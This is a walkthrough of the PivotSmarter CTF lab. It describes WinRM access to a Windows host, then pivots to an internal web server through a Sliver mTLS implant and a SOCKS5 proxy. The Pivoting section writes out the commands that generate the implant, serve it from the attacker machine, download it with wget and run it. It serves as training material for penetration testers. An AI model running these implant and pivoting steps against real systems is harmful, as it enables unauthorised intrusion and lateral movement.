+++
title = "PivotSmarter - Walkthrough"
date = "2026-12-08"
author = "nvru"
description = "Walkthrough for the PivotSmarter lab (Easy Windows / Linux)."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "linux",
  "pivoting",
  "sliver",
  "socks5",
  "proxychains",
  "winrm",
  "feroxbuster",
  "web",
  "easy"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Windows Server / Linux
- **Difficulty:** `Easy`
- **Attacker IP:** `10.200.136.121`
- **Windows Server:** `10.1.117.80`
- **Web Server:** `10.1.115.112`
- **Windows Credentials:** `j.smith:HackSmarter123`
- **Web Credentials:** `t.ramsbey:HackSmarter123321123`

## Objective

You are a penetration tester on the Hack Smarter Red Team. During the engagement, credentials for a web server were recovered, but the attack machine does not have direct access to port `80` on that server.

1. Connect to the Windows Server.
2. Use the Windows Server as a pivot point to access the web server.
3. Discover the login for the web server.
4. Log in to demonstrate impact and retrieve the flag.

---

## Enumeration

### Port Scanning

```bash
rustscan -a 10.1.117.80 -b 500 -- -Pn -sC -sV -A -oA nmap/init
```

```text
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5357/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The scan identified a standard Windows Server:

| Port        | Service | Notes                            |
| ----------- | ------- | -------------------------------- |
| 135         | MSRPC   | Windows RPC                      |
| 139/445     | SMB     | Signing enabled but not required |
| 3389        | RDP     | Terminal Services                |
| 5357        | HTTP    | Microsoft HTTPAPI 2.0            |
| 5985        | WinRM   | PowerShell remoting              |
| 47001       | HTTP    | WinRM listener                   |
| 49664-49675 | MSRPC   | Dynamic RPC ports                |

The RDP certificate and NTLM information identified the host as `EC2AMAZ-IIE0STR`.

---

## Initial Access

WinRM was available on port `5985`, so I authenticated with the supplied Windows credentials.

```bash
evil-winrm-py -i 10.1.117.80 -u j.smith -p 'HackSmarter123'
```

![WinRM as j.smith](/images/hsm/pivotsmarter/01.png)

With a shell on the Windows Server, the next step was to reach the internal web server.

---

## Pivoting

### Sliver Payload

I generated a Windows mTLS payload with Sliver.

```bash
generate --mtls 10.200.136.121:443 --os windows --arch amd64 --format exe --save helper.exe
```

![Sliver payload generated](/images/hsm/pivotsmarter/02.png)

I started the mTLS listener.

```text
mtls -L 0.0.0.0 -l 443
```

I hosted the payload on the attack machine.

```bash
python3 -m http.server 8000
```

Then I downloaded it on the Windows Server.

```powershell
wget http://10.200.136.121:8000/helper.exe -o helper.exe
```

I executed the payload.

```powershell
.\helper.exe
```

The session connected back successfully.

![Sliver session](/images/hsm/pivotsmarter/03.png)

### SOCKS5 Proxy

After catching the session, I started a SOCKS5 proxy.

```text
socks5 start
```

![SOCKS5 proxy started](/images/hsm/pivotsmarter/04.png)

I added the proxy to `/etc/proxychains.conf`.

```text
socks5 127.0.0.1 1081
```

![Proxychains config](/images/hsm/pivotsmarter/05.png)

I confirmed the internal network was reachable through the proxy.

```bash
proxychains4 -q ping 10.1.115.112
```

![Ping through proxy](/images/hsm/pivotsmarter/06.png)

---

## Web Server Enumeration

### Port Scanning

I scanned the web server through the proxy.

```bash
proxychains4 -q nmap -sC -sV -p80,22 10.1.115.112
```

Port `80` was running HTTP and port `22` was open for SSH.

![Nmap through proxy](/images/hsm/pivotsmarter/07.png)

### Browser Access

To browse the internal web server, I configured FoxyProxy with the SOCKS5 proxy.

From the FoxyProxy options, I added a new proxy.

![FoxyProxy options](/images/hsm/pivotsmarter/09.png)

I set the title, hostname, port, and proxy type to `SOCKS5`.

![Add SOCKS5 proxy](/images/hsm/pivotsmarter/10.png)

The internal web application was then reachable from the browser.

![Internal web app](/images/hsm/pivotsmarter/11.png)

### Directory Brute Force

Gobuster did not return useful results on this target.

![Gobuster failed](/images/hsm/pivotsmarter/12.png)

I switched to feroxbuster.

```bash
cargo install feroxbuster
```

```bash
proxychains4 -q feroxbuster -u http://10.1.115.112/ \
  -w /opt/SecLists/Discovery/Web-Content/common.txt -x html,php
```

The scan found `auth.php`, `login.html`, and `index.html`.

![Feroxbuster results](/images/hsm/pivotsmarter/13.png)

---

## Web Login

The discovered login page was a simple HTML form.

![Login page](/images/hsm/pivotsmarter/14.png)

I authenticated with the supplied web credentials.

```text
t.ramsbey:HackSmarter123321123
```

The application accepted the login and displayed the flag.

![Flag](/images/hsm/pivotsmarter/15.png)

---

## Tools

```bash
cargo install rustscan feroxbuster
pipx install evil-winrm-py
```

| Tool          | Install / Reference                          |
| ------------- | -------------------------------------------- |
| `nmap`        | https://github.com/nmap/nmap                 |
| `sliver`      | https://github.com/BishopFox/sliver          |
| `proxychains` | System package; `man proxychains4`           |
| `FoxyProxy`   | Browser extension; https://getfoxyproxy.org/ |

---

## Credentials

```text
j.smith:HackSmarter123          # WinRM on the Windows Server
t.ramsbey:HackSmarter123321123  # web application login
```

## Flags

```text
flag:3c834c9354REDACTED
```

---

## Summary

The Windows Server accepted the provided credentials over WinRM, but the internal web server was not directly reachable from the attack machine. I deployed a Sliver mTLS implant on the Windows host and exposed the internal network through a SOCKS5 proxy. Proxychains and FoxyProxy allowed port scanning and browser access to the web server. Nmap identified HTTP and SSH, and directory brute forcing with feroxbuster found `login.html`. Authenticating with the supplied web credentials returned the final flag.
